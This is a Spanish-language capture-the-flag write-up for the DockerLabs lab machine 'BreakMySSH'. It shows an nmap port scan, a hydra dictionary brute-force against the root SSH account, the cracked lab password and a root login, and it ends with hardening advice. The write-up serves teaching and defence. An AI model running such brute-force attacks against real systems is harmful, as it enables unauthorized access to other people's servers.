# Writeup: BreakMySSH (DockerLabs)

## Información General
* **Plataforma:** DockerLabs
* **Máquina:** BreakMySSH
* **Dificultad:** Muy Fácil
* **Sistema Operativo:** Linux
* **Técnicas aplicadas:** Escaneo de puertos (`nmap`), fuerza bruta SSH (`hydra`) y acceso privilegiado directo como `root`.

---

## 1. Reconocimiento

Comenzamos realizando un escaneo de puertos y servicios con `nmap` sobre la IP objetivo (`172.17.0.2`):

```bash
nmap -p- --open -sS --min-rate 5000 -n -Pn -sV 172.17.0.2
```

El escaneo revela un único puerto abierto:
* **22/tcp:** OpenSSH 7.7 (protocol 2.0)

![Escaneo de puertos con Nmap](img/Escaneo_de_puertos.png)

---

## 2. Explotación (Fuerza Bruta SSH)

Al contar únicamente con el servicio SSH expuesto y sin vectores web disponibles, lanzamos un ataque de fuerza bruta por diccionario apuntando al usuario `root` con `hydra` y `rockyou.txt`:

```bash
hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://172.17.0.2
```

En pocos segundos obtenemos credenciales válidas:
* **Usuario:** `root`
* **Contraseña:** `estrella`

![Fuerza bruta SSH con Hydra](img/Obtencion_de_credenciales.png)

---

## 3. Acceso y Verificación

Nos conectamos por SSH directamente con las credenciales obtenidas:

```bash
ssh root@172.17.0.2
```

Una vez dentro, verificamos nuestra identidad en el sistema con `whoami`, confirmando el acceso total como **root**:

```bash
whoami
```

![Verificación de acceso root](img/image_Obtencion_de_acceso_root.png)

---

## 4. Mitigación y Remediación

Para asegurar un servicio SSH en entornos reales frente a este tipo de ataques:
1. **Deshabilitar el login directo de `root`:** Configurar `PermitRootLogin no` en `/etc/ssh/sshd_config`.
2. **Autenticación por llaves:** Desactivar el inicio de sesión mediante contraseña (`PasswordAuthentication no`) y exigir llaves SSH (`PubkeyAuthentication yes`).
3. **Protección contra fuerza bruta:** Implementar herramientas como `fail2ban` para bloquear temporalmente las direcciones IP tras múltiples intentos fallidos.

